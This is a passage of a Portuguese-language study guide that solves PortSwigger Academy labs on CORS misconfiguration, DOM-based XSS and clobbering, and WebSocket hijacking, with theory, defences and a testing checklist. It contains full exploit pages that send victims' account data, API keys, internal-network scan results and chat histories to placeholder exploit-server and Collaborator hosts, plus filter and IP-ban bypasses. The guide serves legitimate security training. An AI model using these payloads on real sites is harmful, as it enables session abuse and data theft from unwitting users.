**Análise:** O servidor aceita `Origin: null` e responde com `Access-Control-Allow-Origin: null`. Iframes sandboxed geram requisições com origin nula, contornando a SOP.

**Verificação:**
```http
GET /accountDetails
Origin: null

→

Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <!--
      iframe sandbox gera requisições com Origin: null
      allow-scripts: necessário para executar o script interno
      allow-top-navigation: necessário para redirecionar ao log
      allow-forms: boa prática de mínimo privilégio
    -->
    <iframe sandbox="allow-scripts allow-top-navigation allow-forms"
            srcdoc="<script>
      var req = new XMLHttpRequest();

      req.onload = function() {
        location = 'https://SEU-EXPLOIT-SERVER-ID.exploit-server.net/log?key='
                   + encodeURIComponent(this.responseText);
      };

      req.open('GET', 'https://SEU-LAB-ID.web-security-academy.net/accountDetails', true);
      req.withCredentials = true;
      req.send();
    </script>">
    </iframe>
  </body>
</html>
```

**Passos:**
1. Testar com `Origin: null` no Burp para confirmar vulnerabilidade
2. Montar exploit com iframe sandboxed usando `srcdoc`
3. Hospedar no exploit server e entregar à vítima

---

### Lab 3 — CORS Vulnerability with Trusted Insecure Protocols
**Nível:** Practitioner  
**Objetivo:** Encadear XSS em subdomínio HTTP com CORS misconfiguration para roubar dados

**Análise:** O servidor principal (HTTPS) confia em todos os subdomínios, incluindo `http://stock.SEU-LAB-ID.web-security-academy.net`. Esse subdomínio HTTP:
- Está na whitelist CORS
- Tem parâmetro `productId` vulnerável a XSS refletido
- Pode ser explorado via MITM (sem HTTPS)

**Cadeia de ataque:**
```
Exploit server → vítima acessa URL HTTP do subdomain stock
→ Payload XSS injetado via productId
→ XSS executa requisição CORS autenticada para HTTPS principal
→ Resposta com apikey exfiltrada para log do atacante
```

**Exploit HTML completo:**
```html
<script>
  /*
   * Força vítima a visitar subdomain HTTP com XSS injetado.
   * O XSS no subdomain faz requisição CORS autenticada ao site principal HTTPS.
   * O CORS aceita pois stock.SEU-LAB-ID.web-security-academy.net está na whitelist.
   * %3c/script> = </script> URL-encoded para fechar a tag dentro da URL
   */
  document.location = "http://stock.SEU-LAB-ID.web-security-academy.net/?productId="
    + "<script>"
    + "var req=new XMLHttpRequest();"
    + "req.onload=function(){"
    + "  location='https://SEU-EXPLOIT-SERVER.exploit-server.net/log?key='+encodeURIComponent(this.responseText);"
    + "};"
    + "req.open('get','https://SEU-LAB-ID.web-security-academy.net/accountDetails',true);"
    + "req.withCredentials=true;"
    + "req.send();"
    + "%3c/script>"
    + "&storeId=1";
</script>
```

**Passos:**
1. Confirmar whitelist CORS aceita subdomínio: adicionar `Origin: http://stock.SEU-LAB-ID.web-security-academy.net`
2. Confirmar XSS no parâmetro `productId` do subdomínio
3. Montar exploit que redireciona para o subdomain com XSS
4. Hospedar no exploit server e entregar à vítima

---

### Lab 4 — CORS Vulnerability with Internal Network Pivot Attack
**Nível:** Expert  
**Objetivo:** Descobrir endpoint interno via CORS e exfiltrar dados de rede interna

**Análise:** Esse lab envolve múltiplas etapas para pivotear para serviços internos:
1. Escanear rede interna via requisições CORS (identificar IPs/endpoints)
2. Explorar endpoint interno encontrado
3. Usar CORS do endpoint interno para acessar recursos protegidos

**Fase 1 — Scan de rede interna:**
```html
<script>
  // Escanear range de IPs interno para encontrar servidor web
  var targets = [];
  for (var i = 1; i <= 254; i++) {
    targets.push('192.168.0.' + i);
  }

  targets.forEach(function(ip) {
    var req = new XMLHttpRequest();
    req.timeout = 500;
    req.onload = function() {
      // IP respondeu — exfiltrar
      fetch('https://SEU-EXPLOIT-SERVER.exploit-server.net/log?ip=' + ip);
    };
    req.open('GET', 'http://' + ip + '/', true);
    req.send();
  });
</script>
```

**Fase 2 — Exploit do endpoint interno (após descobrir IP):**
```html
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {
    // Exfiltrar resposta do serviço interno
    location = 'https://SEU-EXPLOIT-SERVER.exploit-server.net/log?data='
               + encodeURIComponent(this.responseText);
  };
  // Substituir pelo IP descoberto no scan
  req.open('GET', 'http://192.168.0.X/admin', true);
  req.withCredentials = true;
  req.send();
</script>
```

**Passos:**
1. Montar exploit de scan e hospedar no exploit server
2. Entregar à vítima → verificar log para descobrir IP ativo
3. Montar exploit de acesso ao endpoint interno com o IP descoberto
4. Exfiltrar dados sensíveis do serviço interno

---

### Referências Adicionais CORS

- https://portswigger.net/web-security/cors
- https://portswigger.net/web-security/cors/access-control-allow-origin

---
---

# 4. DOM-based Vulnerabilities

---

## Teoria

### O Modelo DOM

O Document Object Model (DOM) é a representação em árvore que o navegador cria de uma página HTML. Vulnerabilidades DOM-based surgem quando **código JavaScript processa dados controláveis por um atacante (sources) e os passa para funções perigosas (sinks)** sem sanitização adequada.

### Taint Flow — O Conceito Central

```
SOURCE                     TAINT FLOW                    SINK
(dado controlado     →  (código JavaScript que      →  (função perigosa
 pelo atacante)          processa sem validação)         que executa o dado)

location.hash       →  var x = location.hash.slice(1)  →  document.write(x)
                        se x = "<script>alert(1)</script>"  EXECUTA XSS
```

### Sources Comuns

```javascript
// URL
location.search        // ?param=valor
location.hash          // #fragmento
location.href          // URL completa
document.URL
document.referrer

// Storage e Cookies
document.cookie
localStorage
sessionStorage
indexedDB

// Mensagens e Janelas
window.name
postMessage (data)
history.pushState / replaceState

// Dados da página
document.body.innerHTML  // se contiver dados externos
```

### Sinks Perigosos por Categoria

| Categoria | Sink | Vulnerabilidade |
|-----------|------|-----------------|
| **Execução JS** | `eval()` | JS Injection |
| **Execução JS** | `Function()` | JS Injection |
| **Execução JS** | `setTimeout(fn, 0)` | JS Injection |
| **Execução JS** | `setInterval(fn, 0)` | JS Injection |
| **DOM Manipulation** | `document.write()` | DOM XSS |
| **DOM Manipulation** | `element.innerHTML` | DOM XSS |
| **DOM Manipulation** | `element.outerHTML` | DOM XSS |
| **DOM Manipulation** | `element.insertAdjacentHTML` | DOM XSS |
| **Navegação** | `location` | Open Redirect / JS Injection |
| **Navegação** | `location.href` | Open Redirect / JS Injection |
| **Navegação** | `location.replace()` | Open Redirect |
| **Cookie** | `document.cookie` | Cookie Manipulation |
| **Recursos** | `element.src` | Link Manipulation |
| **Recursos** | `XMLHttpRequest.open()` | AJAX Manipulation |
| **jQuery** | `$()` com string HTML | DOM XSS |
| **jQuery** | `$.ajax()` | AJAX Manipulation |

---

## Labs de DOM-based Vulnerabilities

---

### Lab 1 — DOM XSS via Web Messages (postMessage)
**Nível:** Apprentice  
**Objetivo:** Usar `postMessage()` para injetar HTML no DOM e chamar `print()`

**Análise:** A página contém um event listener que recebe mensagens e as insere diretamente em uma div com `innerHTML` sem validação de origem ou sanitização:

```javascript
// Código vulnerável na página alvo
window.addEventListener('message', function(e) {
  document.getElementById('ads').innerHTML = e.data;
});
```

**Fluxo do ataque:**
```
Exploit server (iframe) → postMessage('<img src=1 onerror=print()>') → página alvo
→ listener insere no innerHTML → navegador tenta carregar imagem inexistente
→ onerror dispara → print() executado
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <!--
      1. O iframe carrega a página alvo
      2. onload dispara postMessage com payload XSS
      3. O listener da página alvo insere no innerHTML sem sanitizar
      4. onerror executa print()
      
      '*' como targetOrigin permite enviar para qualquer origem
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/"
      onload="this.contentWindow.postMessage('<img src=1 onerror=print()>', '*')">
    </iframe>
  </body>
</html>
```

**Passos:**
1. Inspecionar o código da página alvo — localizar `addEventListener('message', ...)`
2. Identificar que o handler usa `innerHTML` sem validação
3. Hospedar exploit no exploit server e entregar à vítima

---

### Lab 2 — DOM XSS via Web Messages e JavaScript URL
**Nível:** Practitioner  
**Objetivo:** Bypassar verificação fraca de `indexOf` para injetar `javascript:` URL

**Análise:** A página tem um listener que verifica se a mensagem contém `"http:"` ou `"https:"` usando `indexOf()`, depois atribui a mensagem a `location.href`:

```javascript
// Código vulnerável
window.addEventListener('message', function(e) {
  var url = e.data;
  if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
  }
});
```

**Bypass:** A verificação usa `indexOf` para encontrar a string em **qualquer posição**. O payload `javascript:print()//http:` contém `http:` (no comentário) e passa a validação, mas o navegador executa o protocolo `javascript:`.

**Exploit HTML completo:**
```html
<html>
  <body>
    <!--
      Payload: javascript:print()//http:
      - "javascript:" → protocolo executado pelo location.href
      - "print()" → função executada
      - "//http:" → comentário JavaScript que satisfaz a verificação indexOf
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/"
      onload="this.contentWindow.postMessage('javascript:print()//http:', '*')">
    </iframe>
  </body>
</html>
```

**Passos:**
1. Localizar o listener com verificação de `indexOf` no código da página
2. Identificar que o resultado é atribuído a `location.href`
3. Construir payload que satisfaz `indexOf('http:')` mas executa JavaScript
4. Hospedar e entregar à vítima

---

### Lab 3 — DOM XSS via Web Messages e JSON.parse
**Nível:** Practitioner  
**Objetivo:** Explorar handler de JSON para injetar URL JavaScript via propriedade de objeto

**Análise:** A página possui um listener que parseia a mensagem como JSON e processa com um switch-case:

```javascript
// Código vulnerável
window.addEventListener('message', function(e) {
  var data = JSON.parse(e.data);
  switch(data.type) {
    case 'load-channel':
      // Atribui data.url ao src de um iframe → vetor de injeção
      document.querySelector('#' + data.id).src = data.url;
      break;
  }
});
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <!--
      Enviamos JSON com:
      - type: "load-channel" → ativa o case vulnerável
      - url: "javascript:print()" → executado quando atribuído ao src do iframe
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/"
      onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}", "*")'>
    </iframe>
  </body>
</html>
```

**Passos:**
1. Inspecionar o listener — identificar switch-case com `load-channel`
2. Analisar o sink: se `url` vai para atributo `src` de iframe, é explorável com `javascript:`
3. Construir JSON com `type` e `url` corretos
4. Hospedar e entregar à vítima

---

### Lab 4 — DOM-based Open Redirection
**Nível:** Apprentice  
**Objetivo:** Explorar parâmetro `url` para redirecionar vítima ao exploit server

**Análise:** A página de post de blog contém um link "Back to Blog" cujo `href` é construído dinamicamente a partir do parâmetro `url` na query string, com validação via regex fraca:

```javascript
// Código vulnerável
var url = /url=(https?:\/\/.+)/.exec(location.search);
if (url) {
  document.getElementById('backLink').href = url[1];
}
```

**A regex exige `https?://` mas não valida o domínio** — qualquer URL absoluta passa.

**Payload de exploit:**
```
https://SEU-LAB-ID.web-security-academy.net/post?postId=4&url=https://SEU-EXPLOIT-SERVER.exploit-server.net/
```

**Passos:**
1. Acessar um post de blog e inspecionar o link "Back to Blog" no código
2. Identificar que `href` é construído a partir de `?url=`
3. Substituir o valor de `url` pelo exploit server
4. Confirmar redirecionamento → entregar URL à vítima

---

### Lab 5 — DOM-based Cookie Manipulation
**Nível:** Practitioner  
**Objetivo:** Injetar payload XSS em cookie via URL maliciosa e disparar na página inicial

**Análise:** A aplicação armazena o URL do último produto visitado em um cookie chamado `lastViewedProduct`, usando dados da URL atual sem sanitização:

```javascript
// Código vulnerável na página de produto
document.cookie = 'lastViewedProduct=' + window.location.href;
```

A página inicial então usa esse cookie para renderizar um link "Last viewed product":

```javascript
// Na página inicial — sink vulnerável
document.write('<a href="' + lastViewedProduct + '">Last viewed</a>');
```

**Cadeia de ataque:**
```
1. Exploit: iframe carrega produto com URL contendo payload XSS
2. URL maliciosa é salva no cookie lastViewedProduct
3. iframe redireciona para página inicial
4. Página inicial renderiza o cookie no HTML → XSS executa
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <!--
      Passo 1: Iframe carrega produto com XSS na URL → salva no cookie
      Passo 2: onload redireciona para página inicial
      Passo 3: Página inicial usa document.write com o cookie → XSS executa
      
      window.x previne loop infinito de redirecionamentos
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>"
      onload="if(!window.x) { this.src='https://SEU-LAB-ID.web-security-academy.net'; window.x=1; }">
    </iframe>
  </body>
</html>
```

**Passos:**
1. Identificar que `document.cookie` armazena `window.location.href`
2. Identificar que a página inicial usa o cookie em `document.write()`
3. Montar URL de produto com payload XSS no query string
4. Usar iframe com onload para: (a) salvar payload no cookie, (b) redirecionar para home

---

### Lab 6 — DOM XSS via document.write com location.search
**Nível:** Apprentice  
**Objetivo:** Injetar XSS via parâmetro de busca que vai para `document.write()`

**Análise:** A função de busca usa `document.write()` para inserir um elemento `<img>` na página, construindo o `src` com o termo de busca diretamente da URL:

```javascript
// Código vulnerável
function trackSearch(query) {
  document.write('<img src="/resources/images/tracker.gif?searchTerms=' + query + '">');
}

var query = (new URLSearchParams(window.location.search)).get('search');
if (query) {
  trackSearch(query);
}
```

**Payload:** Fechar atributo `src`, fechar tag `<img>` e injetar `<svg>` com evento:

```
" onload=alert(1)//
```

Resultado no DOM:
```html
<img src="/resources/images/tracker.gif?searchTerms=" onload=alert(1)//">
```

**URL de exploit:**
```
https://SEU-LAB-ID.web-security-academy.net/?search=%22%3E%3Csvg%20onload%3Dprint()%3E
```

Que decodificado é:
```
?search="><svg onload=print()>
```

**Passos:**
1. Procurar no código fonte o uso de `document.write` com dados do `location.search`
2. Identificar o contexto de inserção (dentro de atributo `src`, dentro de tag, etc.)
3. Construir payload para escapar o contexto atual
4. Confirmar execução de `print()` ou `alert()`

---

### Lab 7 — DOM Clobbering para Bypass de Filtros HTML
**Nível:** Expert  
**Objetivo:** Usar DOM clobbering para sobrescrever variável JavaScript e carregar script malicioso

**Análise:** DOM clobbering permite que elementos HTML sobrescrevam propriedades globais JavaScript. O padrão vulnerável comum:

```javascript
// Código vulnerável
var someObject = window.someObject || {};
var script = document.createElement('script');
script.src = someObject.url;         // se someObject.url for clobbered → RCE
document.body.appendChild(script);
```

**Técnica de clobbering com elementos âncora:**

```html
<!-- Injete este HTML num campo que aceita HTML (ex: comentário) -->
<!-- Dois elementos com mesmo ID criam uma coleção HTML -->
<a id=someObject><a id=someObject name=url href=//SEU-EXPLOIT-SERVER.exploit-server.net/malicious.js>
```

**Como funciona:**
- `window.someObject` agora é a coleção HTML (dois elementos `<a>` com mesmo ID)
- `someObject.url` retorna o `href` do segundo elemento (propriedade `name=url`)
- O script malicioso é carregado do servidor do atacante

**HTML Clobbering com Forms:**
```html
<!-- Clobbering de propriedade 'attributes' para bypass de filtros -->
<form onclick=alert(1)><input id=attributes>Clique aqui
```

**Defesas:**
- `DOMPurify` com configuração adequada bloqueia clobbering
- Verificar se objeto é instância legítima antes de usar suas propriedades
- Evitar padrão `window.variavel || {}` com propriedades críticas

---

### Referências Adicionais DOM-based

- https://portswigger.net/web-security/dom-based
- https://portswigger.net/web-security/cross-site-scripting/dom-based
- https://portswigger.net/web-security/dom-based/controlling-the-web-message-source
- https://portswigger.net/web-security/dom-based/open-redirection
- https://portswigger.net/web-security/dom-based/cookie-manipulation
- https://portswigger.net/web-security/dom-based/javascript-injection
- https://portswigger.net/web-security/dom-based/dom-clobbering

---
---

# 5. WebSockets

---

## Teoria

### O que são WebSockets?

WebSockets são um protocolo de comunicação bidirecional e persistente entre cliente e servidor, iniciado sobre HTTP. Diferente do HTTP tradicional (requisição-resposta), WebSockets mantêm uma conexão aberta para troca assíncrona de mensagens em tempo real.

### Comparação HTTP vs WebSockets

| Característica | HTTP | WebSocket |
|----------------|------|-----------|
| Direção | Unidirecional (req/resp) | Bidirecional |
| Persistência | Conexão fecha após resposta | Conexão permanece aberta |
| Overhead | Header em cada requisição | Header apenas no handshake |
| Uso ideal | APIs REST, páginas web | Chat, jogos, dados em tempo real |
| Protocolo URI | `http://` / `https://` | `ws://` / `wss://` |

### O Handshake WebSocket

A conexão começa como HTTP e faz "upgrade":

```http
# Requisição do cliente:
GET /chat HTTP/1.1
Host: alvo.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: Iv8io/9s+lYFgZWcXczP8Q==
Sec-WebSocket-Version: 13
Origin: https://alvo.com
Cookie: session=COOKIE_DA_SESSAO

# Resposta do servidor (aceite):
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: hsBlbuDTkk24srzEOTBUlZAlC2g=
```

**Importante:** `Sec-WebSocket-Key` e `Sec-WebSocket-Accept` servem apenas para prevenir uso indevido de cache HTTP — **não são mecanismo de autenticação**.

### Testes com Burp Suite

```
Proxy → WebSockets history: visualiza todas as mensagens
Proxy → Intercept: intercepta mensagens para modificar
Repeater: permite reenviar e criar novas mensagens WebSocket
```

---

## Labs de WebSockets

---

### Lab 1 — Manipulando Mensagens WebSocket para Explorar Vulnerabilidades
**Nível:** Apprentice  
**Objetivo:** Injetar XSS via mensagem WebSocket para executar `alert(1)` no navegador do agente

**Análise:** A aplicação de chat ao vivo transmite mensagens via WebSocket. O servidor renderiza as mensagens no navegador do agente de suporte sem sanitização — XSS refletido via WebSocket.

**Fluxo de ataque:**
```
Vítima/atacante envia mensagem WebSocket com payload XSS
→ Servidor retransmite mensagem para o agente de suporte
→ Agente vê a mensagem renderizada sem sanitização
→ XSS executa no navegador do agente
```

**Testando a vulnerabilidade no Burp:**
1. Abrir o chat ao vivo → enviar mensagem normal
2. No Burp Proxy → WebSockets history → localizar a mensagem enviada
3. Com botão direito → "Send to Repeater"
4. No Repeater, modificar o corpo da mensagem para:

```json
{"message":"<img src=1 onerror='alert(1)'>"}
```

5. Enviar a mensagem modificada — `alert(1)` executa no navegador do agente

**Payload alternativo (sem aspas):**
```json
{"message":"<img src=x onerror=alert`1`>"}
```

**Passos completos:**
1. Interceptar mensagem WebSocket no Burp Proxy
2. Testar envio de `<` para verificar se há encoding no cliente
3. Se não houver encoding, interceptar e modificar payload antes do envio
4. Substituir mensagem por payload XSS completo
5. Verificar execução no chat

---

### Lab 2 — Manipulando o Handshake WebSocket para Explorar Vulnerabilidades
**Nível:** Practitioner  
**Objetivo:** Bypassar filtro XSS baseado em IP usando header `X-Forwarded-For` e ofuscação de payload

**Análise:** A aplicação tem:
- Filtro XSS agressivo que detecta e bloqueia payloads comuns
- Sistema de banimento de IP após detecção de XSS
- Validação no lado do servidor via IP

**Técnicas de bypass:**
1. **Bypass de IP ban:** Adicionar `X-Forwarded-For: IP_DIFERENTE` ao handshake WebSocket para "spoof" o IP
2. **Bypass de filtro:** Ofuscar payload com variação de capitalização

**Payload ofuscado (bypass de filtro case-sensitive):**
```
<img src=1 oNeRrOr=alert`1`>
```

**Procedimento completo no Burp:**

**Passo 1 — Enviar payload normal (será bloqueado):**
```json
{"message":"<img src=1 onerror=alert(1)>"}
```

**Passo 2 — Adicionar header ao handshake para novo IP:**
1. No Burp Proxy → Intercept ON
2. Recarregar o chat (novo handshake)
3. Interceptar o handshake WebSocket
4. Adicionar header: `X-Forwarded-For: 1.2.3.4` (IP qualquer não banido)
5. Encaminhar o handshake

**Passo 3 — Enviar payload ofuscado:**
```json
{"message":"<img src=1 oNeRrOr=alert`1`>"}
```

**Variações de ofuscação:**
```html
<img SrC=1 OnErRoR=alert(1)>
<IMG SRC=x onERROR=alert(1)>
<iMg src=1 onerror=alert`1`>
```

---

### Lab 3 — Cross-Site WebSocket Hijacking (CSWSH)
**Nível:** Practitioner  
**Objetivo:** Sequestrar conexão WebSocket autenticada para exfiltrar histórico de chat com credenciais

**Análise:** Cross-Site WebSocket Hijacking (CSWSH) é o equivalente do CSRF para WebSockets. O handshake:
- Usa apenas cookie de sessão para autenticação
- **Não possui token CSRF** no header ou mensagem de handshake
- Não valida o header `Origin`

Isso permite que uma página maliciosa abra uma conexão WebSocket **no contexto da sessão da vítima**.

**Por que `Sec-WebSocket-Key` não protege:** Esse header é apenas para garantir que o servidor suporta WebSocket (cache/proxy prevention) — não é segredo, não é token de autenticação.

**Exploit HTML completo:**
```html
<html>
  <body>
    <script>
      /*
       * Esta página maliciosa estabelece conexão WebSocket
       * usando os cookies de sessão da vítima (incluídos automaticamente).
       * O servidor aceita pois não verifica a Origem nem tem token CSRF.
       */
      var ws = new WebSocket('wss://SEU-LAB-ID.web-security-academy.net/chat');

      ws.onopen = function() {
        // Solicitar histórico do chat ao servidor
        ws.send("READY");
      };

      ws.onmessage = function(event) {
        // Cada mensagem recebida (incluindo histórico) é exfiltrada
        fetch('https://SEU-EXPLOIT-SERVER.exploit-server.net/log', {
          method: 'POST',
          mode: 'no-cors',
          body: event.data
        });
      };
    </script>
  </body>
</html>
```

**Versão com Burp Collaborator:**
```javascript
var ws = new WebSocket('wss://SEU-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send("READY"); };
ws.onmessage = function(event) {
  fetch('https://SEU-COLABORADOR.oastify.com', {
    method: 'POST',
    mode: 'no-cors',
    body: event.data
  });
};
```

**Passos:**
1. Abrir o chat e analisar o handshake WebSocket no Burp — confirmar ausência de token CSRF
2. Verificar que o servidor não valida o header `Origin`
3. Hospedar exploit no exploit server
4. Entregar à vítima autenticada
5. Verificar log do exploit server — histórico do chat com credenciais em texto plano
6. Usar as credenciais para autenticar e completar o lab

**Verificação de vulnerabilidade (Burp Repeater):**
```http
# Modificar Origin no handshake:
GET /chat HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Upgrade: websocket
Connection: Upgrade
Origin: https://site-qualquer.com
Sec-WebSocket-Key: ...

# Se aceitar → vulnerável a CSWSH
HTTP/1.1 101 Switching Protocols
```

---

### Defesas para WebSockets

| Defesa | Implementação |
|--------|---------------|
| Usar `wss://` | WebSocket sobre TLS obrigatório em produção |
| Validar `Origin` no handshake | Rejeitar conexões de origens não confiáveis |
| Token CSRF no handshake | Incluir token imprevisível na URL ou header |
| Autenticação na mensagem | Não depender apenas do cookie de sessão |
| Sanitizar dados | Tratar todas as mensagens recebidas como não confiáveis |

**Implementação de proteção CSRF em WebSocket:**
```javascript
// Servidor: gerar token e incluir na página
var csrfToken = generateSecureToken();

// Cliente: incluir token na URL do WebSocket
var ws = new WebSocket('wss://alvo.com/chat?csrf=' + csrfToken);

// Servidor: validar token no handshake antes de aceitar conexão
```

---

### Referências Adicionais WebSockets

- https://portswigger.net/web-security/websockets
- https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking
- https://portswigger.net/web-security/websockets/lab-manipulating-messages-to-exploit-vulnerabilities
- https://portswigger.net/web-security/websockets/lab-manipulating-handshake-to-exploit-vulnerabilities
- https://portswigger.net/web-security/websockets/lab-cross-site-websocket-hijacking

---
---

# 6. Referências e Recursos Externos

---

## PortSwigger Web Security Academy

| Tópico | URL |
|--------|-----|
| CSRF | https://portswigger.net/web-security/csrf |
| CSRF — Bypass de Token | https://portswigger.net/web-security/csrf/bypassing-token-validation |
| CSRF — Bypass SameSite | https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions |
| CSRF — Bypass Referer | https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses |
| Clickjacking | https://portswigger.net/web-security/clickjacking |
| CORS | https://portswigger.net/web-security/cors |
| DOM-based | https://portswigger.net/web-security/dom-based |
| DOM Clobbering | https://portswigger.net/web-security/dom-based/dom-clobbering |
| WebSockets | https://portswigger.net/web-security/websockets |
| CSWSH | https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking |
| Todos os Labs | https://portswigger.net/web-security/all-labs |

## Cheat Sheets Úteis

| Recurso | URL |
|---------|-----|
| XSS Cheat Sheet | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet |
| Burp Suite Documentation | https://portswigger.net/burp/documentation |

## Ferramentas Recomendadas

| Ferramenta | Uso |
|------------|-----|
| **Burp Suite** | Interceptação, modificação e replay de requisições HTTP/WebSocket |
| **Burp Collaborator** | Receber dados exfiltrados out-of-band |
| **OWASP ZAP** | Alternativa open-source para scanning |
| **Browser DevTools** | Inspecionar DOM, cookies, WebSocket frames |

---

## Checklist Rápido de Testes

### CSRF
- [ ] Formulários sensíveis têm token CSRF?
- [ ] Token é validado no servidor (não apenas no cliente)?
- [ ] Token está vinculado à sessão específica?
- [ ] Token é aceito via GET (quando deveria ser só POST)?
- [ ] Token é aceito se ausente?
- [ ] Cookies têm atributo SameSite=Strict ou Lax?
- [ ] Header Referer é validado adequadamente?

### Clickjacking
- [ ] A página tem `X-Frame-Options: DENY` ou `SAMEORIGIN`?
- [ ] O CSP tem `frame-ancestors 'none'` ou `'self'`?
- [ ] Frame-buster scripts são a única proteção? (bypassável)
- [ ] Ações sensíveis requerem confirmação extra?

### CORS
- [ ] O servidor reflete dinamicamente o header `Origin`?
- [ ] `Access-Control-Allow-Origin: *` está em uso com endpoints sensíveis?
- [ ] `null` está na whitelist?
- [ ] Subdomínios HTTP estão na whitelist de um servidor HTTPS?
- [ ] `Access-Control-Allow-Credentials: true` está habilitado com wildcard?

### DOM-based
- [ ] Dados de `location.search`, `location.hash`, `document.referrer` chegam a sinks?
- [ ] `eval()`, `innerHTML`, `document.write()` são usados com dados externos?
- [ ] Listeners de `postMessage` validam a origem?
- [ ] Cookies são construídos com dados de URL?
- [ ] `location.href` aceita protocolo `javascript:`?

### WebSockets
- [ ] O handshake WebSocket tem token CSRF?
- [ ] O servidor valida o header `Origin` no handshake?
- [ ] Mensagens são sanitizadas antes de renderizar no DOM?
- [ ] A conexão usa `wss://` (TLS)?
- [ ] Dados sensíveis são transmitidos sem criptografia adicional?

---

*Documento criado para fins educacionais e de pesquisa em segurança autorizada.*
*Todos os exploits são baseados nos labs públicos da PortSwigger Web Security Academy.*
